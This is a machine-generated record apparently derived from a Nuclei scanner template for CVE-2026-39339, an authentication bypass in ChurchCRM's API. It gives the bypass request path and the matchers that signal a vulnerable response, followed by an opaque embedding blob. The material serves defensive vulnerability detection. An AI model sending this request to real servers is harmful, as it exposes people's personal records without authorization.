# Slot: fb4fac7e4f1b0a8d
## Domain
security/nuclei/critical

## Invariant
ChurchCRM - API Authentication Bypass via URL Injection

## Context
tags: cve, cve2026, churchcrm, auth-bypass
cwe: CWE-284
provenance: nuclei-templates/http/cves/2026/CVE-2026-39339.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/api/persons/latest?bypass=/api/public']

## Gate
- word part=body values=['PersonId', 'FormattedName', '"people"'] cond=and
- word part=content_type values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
+ej5+xHv+w/2Bhf9Hv8MAO4O/wsQDAHi4w4J9ATTCfbz+xQA5/AFDBT+8fsD/g8YCQcCBv8YB+EDEAz/AQ3XGfwH+OgBDfgA8A4IEQb7Fvb4/fn//fj2GR4L/eIFDOsFF/vkf/H96O8d9Pz1DwgQ/BnpAPsGEfD8AfgVBg34CxkKDQYM/wQHBgfzFPD//fn5/wn1FPDmBjTaDfMMFhsHBQjo/Cr+1/8M8v7x9/L0Ag70BAEK5ALvD/kC6wgE8+cF6OwE/wT7Dukf+QT78PwJ+Qr77AH//P78CQQSC/AM8YgH9QgG5QL8/QUSIerv9w788v8Q8v78BgYFKhH7Bf8GCNwBAPwFJQHqAfnhHPv3BQ7/AggKF//28/v5+gnv9/IMAQIEGPANJQkDBA7k9/v8Afn2/f0K7QML+/z18QEH8p/yDQUJ8Q/x0vgIDQn9AhcS++kECBIuCfELCiAKDeP7FgkP8w/yC+vmFPEL/+X7AiL1B+ntBBgZA+7xBQD6FBL6

## Metadata
- source: marked
- severity: critical
